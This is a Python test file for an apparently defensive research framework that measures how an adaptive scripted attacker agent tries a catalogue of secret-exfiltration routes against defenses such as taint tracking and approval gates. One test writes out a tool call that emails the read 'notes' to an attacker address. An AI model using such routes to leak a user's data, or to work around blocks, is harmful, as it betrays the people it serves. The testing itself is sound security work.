"""Tests for the adaptive scripted attacker, written from its failure-mode list first.

The adaptive model tries a catalogue of named exfiltration routes in order and moves to the
next one only when a call is blocked. Each test names the failure mode it guards against.
"""

import pytest

from assume_breach_agent.adaptive import (
    PREAMBLE,
    AdaptiveModel,
    Route,
    exfiltration_routes,
    run_adaptive,
)
from assume_breach_agent.agent import ANSWER_WITHHELD, BLOCKED
from assume_breach_agent.defenses import STANDARD_CONFIGS, no_defenses
from assume_breach_agent.labels import Value
from assume_breach_agent.model import Finish, Ref, ToolCall
from assume_breach_agent.scenarios import (
    ATTACKER_EMAIL,
    EMAIL_EXFILTRATION,
    EMAIL_EXFILTRATION_BROAD_TASK,
    LEAK_MARKER,
    URL_EXFILTRATION,
    Scenario,
)

ROUTES = exfiltration_routes()
NAMES = [route.name for route in ROUTES]
HOSTS = (EMAIL_EXFILTRATION, EMAIL_EXFILTRATION_BROAD_TASK, URL_EXFILTRATION)
"""Leak scenarios whose world and policy the catalogue runs in (attacker goal: get the secret)."""

TAINT = STANDARD_CONFIGS["Taint tracking only"]


# --- Mechanics -------------------------------------------------------------------


def test_route_names_are_unique_and_the_catalogue_is_not_empty() -> None:
    assert len(NAMES) >= 8
    assert len(NAMES) == len(set(NAMES))


def test_with_nothing_blocking_the_first_route_completes_and_the_model_stops() -> None:
    # Advancing on a non-blocked result would spray every route even when the first worked.
    result = run_adaptive(EMAIL_EXFILTRATION, no_defenses)
    assert result.attempts == ((NAMES[0], "completed"),)
    assert result.succeeded


def test_blocked_routes_are_abandoned_in_order_and_never_repeated() -> None:
    result = run_adaptive(EMAIL_EXFILTRATION, TAINT)
    names = [name for name, _ in result.attempts]
    assert names == NAMES  # every route, in catalogue order, once
    assert all(status in {"blocked", "withheld"} for _, status in result.attempts)
    assert not result.succeeded


def test_a_denied_approval_counts_as_a_block() -> None:
    result = run_adaptive(EMAIL_EXFILTRATION, STANDARD_CONFIGS["Approval gate only"])
    first_name, first_status = result.attempts[0]
    assert (first_name, first_status) == (NAMES[0], "blocked")


def test_an_error_result_counts_as_a_failed_route() -> None:
    routes = (
        Route("broken", (ToolCall("no_such_tool", {}),)),
        Route(
            "email",
            (ToolCall("send_email", {"to": ATTACKER_EMAIL, "subject": "s", "body": Ref("notes")}),),
        ),
    )
    result = run_adaptive(EMAIL_EXFILTRATION, no_defenses, routes=routes)
    assert result.attempts == (("broken", "blocked"), ("email", "completed"))
    assert result.succeeded


def test_an_empty_catalogue_just_answers() -> None:
    result = run_adaptive(EMAIL_EXFILTRATION, no_defenses, routes=())
    assert result.attempts == ()
    assert result.outcome.run.stop_reason == "finished"
    assert not result.succeeded


def test_an_answer_anywhere_but_the_end_is_rejected() -> None:
    # An answer ends the run, so any route after it would silently never be tried.
    early = Route("answer", (Finish("x"),))
    later = Route("email", (ToolCall("send_email", {"to": "a", "subject": "s", "body": "b"}),))
    with pytest.raises(ValueError, match="answer"):
        AdaptiveModel((early, later))
    with pytest.raises(ValueError, match="answer"):
        AdaptiveModel((Route("mid", (Finish("x"), ToolCall("read_inbox", {}))),))


def test_the_step_budget_is_respected() -> None:
    result = run_adaptive(EMAIL_EXFILTRATION, TAINT, max_steps=4)
    assert result.outcome.run.stop_reason == "max_steps"
    assert len(result.outcome.run.steps) == 4


def test_the_preamble_reads_the_secret_before_any_route() -> None:
    result = run_adaptive(EMAIL_EXFILTRATION, no_defenses)
    first = [step.action for step in result.outcome.run.steps[: len(PREAMBLE)]]
    assert first == list(PREAMBLE)


# --- Every route is a real leak (no vacuous route) ---------------------------------


@pytest.mark.parametrize("route", ROUTES, ids=lambda r: r.name)
def test_every_route_leaks_on_its_own_when_nothing_defends(route: Route) -> None:
    result = run_adaptive(EMAIL_EXFILTRATION, no_defenses, routes=(route,))
    assert result.succeeded, route.name


# --- Blocks reveal nothing to the attacker -----------------------------------------


@pytest.mark.parametrize("config", STANDARD_CONFIGS, ids=str)
def test_a_blocked_call_reveals_no_reason(config: str) -> None:
    result = run_adaptive(EMAIL_EXFILTRATION, STANDARD_CONFIGS[config])
    for step in result.outcome.run.steps:
        if not step.executed:
            assert step.result.data in {BLOCKED, ANSWER_WITHHELD} or step.result.data.startswith(
                "error: "
            ), step.result.data


# --- Union property: adapting finds nothing a single route could not ----------------


@pytest.mark.parametrize("config", STANDARD_CONFIGS, ids=str)
@pytest.mark.parametrize("scenario", HOSTS, ids=lambda s: s.id)
def test_adapting_equals_the_union_of_single_routes(scenario: Scenario, config: str) -> None:
    defenses = STANDARD_CONFIGS[config]
    adaptive = run_adaptive(scenario, defenses).succeeded
    any_single = any(run_adaptive(scenario, defenses, routes=(r,)).succeeded for r in ROUTES)
    assert adaptive == any_single


@pytest.mark.parametrize("scenario", HOSTS, ids=lambda s: s.id)
def test_no_route_gets_past_taint_tracking(scenario: Scenario) -> None:
    for name, config in STANDARD_CONFIGS.items():
        if "taint" in name.lower() or name == "All defenses":
            assert not run_adaptive(scenario, config).succeeded, name


# --- The model never knows more than it read ----------------------------------------


def test_retyping_routes_use_only_what_was_actually_read() -> None:
    # If reading the file was blocked, a retyped "secret" must not contain the real one.
    model = AdaptiveModel(ROUTES)
    observations = [Value("inbox text"), Value(BLOCKED)]
    seen: list[str] = []
    model.next_action([])
    model.next_action(observations[:1])
    for _ in range(40):
        action = model.next_action(observations)
        seen.append(repr(action))
        if isinstance(action, Finish):
            break
        observations.append(Value(BLOCKED))
    assert seen
    assert not any(LEAK_MARKER.lower() in text.lower() for text in seen)


def test_asking_again_after_finishing_only_answers_again() -> None:
    model = AdaptiveModel(())
    actions = [model.next_action([]), model.next_action([Value("i")])]
    observations = [Value("i"), Value("notes")]
    first_finish = model.next_action(observations)
    assert isinstance(first_finish, Finish)
    assert isinstance(model.next_action(observations), Finish)
    assert all(isinstance(a, ToolCall) for a in actions)
